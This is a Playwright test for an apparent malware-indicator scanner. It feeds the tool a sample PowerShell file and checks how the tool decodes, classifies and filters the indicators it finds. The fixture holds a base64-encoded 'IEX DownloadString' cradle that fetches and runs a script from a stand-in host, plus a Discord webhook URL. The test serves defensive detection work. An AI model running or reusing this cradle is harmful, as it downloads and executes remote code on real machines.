const { test, expect } = require('@playwright/test');

// Inert text: a base64 UTF-16LE command, one webhook URL and one vendor URL.
const command = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://stage-two.xyz/a.ps1')", 'utf16le').toString('base64');
const sample = [
  'powershell.exe -nop -enc ' + command,
  '$u = "https://discord.com/api/webhooks/123/abcdefgh"',
  '# https://learn.microsoft.com/powershell',
].join('\n');

test('indicators can be classified, filtered and selected', async ({ page }) => {
  const errors = [];
  page.on('pageerror', (error) => errors.push(error.message));
  await page.goto('/');
  await page.locator('#fileinput').setInputFiles({ name: 'sample.ps1', mimeType: 'text/plain', buffer: Buffer.from(sample) });
  await page.getByRole('button', { name: 'Run scan', exact: true }).click();
  await page.locator('.tab[data-tab="indicators"]').click();
  const panel = page.locator('#tab-indicators');

  const hidden = panel.locator('.iocrow', { hasText: 'hxxp://stage-two[.]xyz' });
  await expect(hidden).toContainText('decoded from base64+utf16le');
  await expect(panel.locator('.iocrow', { hasText: 'webhooks' }).first()).toContainText('suspicious infrastructure');

  await hidden.getByRole('checkbox').check();
  await panel.getByRole('button', { name: /^context only/ }).click();
  await expect(panel.locator('.iocrow', { hasText: 'stage-two' })).toHaveCount(0);
  await expect(panel.locator('.iocrow', { hasText: 'learn[.]microsoft[.]com' }).first()).toBeVisible();
  await expect(panel.locator('#selcount')).toHaveText('1 selected');

  await panel.getByRole('button', { name: /^all/ }).click();
  await page.keyboard.press('/');
  await page.keyboard.type('stage-two');
  await expect(panel.locator('.iocrow')).toHaveCount(2);
  expect(errors).toEqual([]);
});
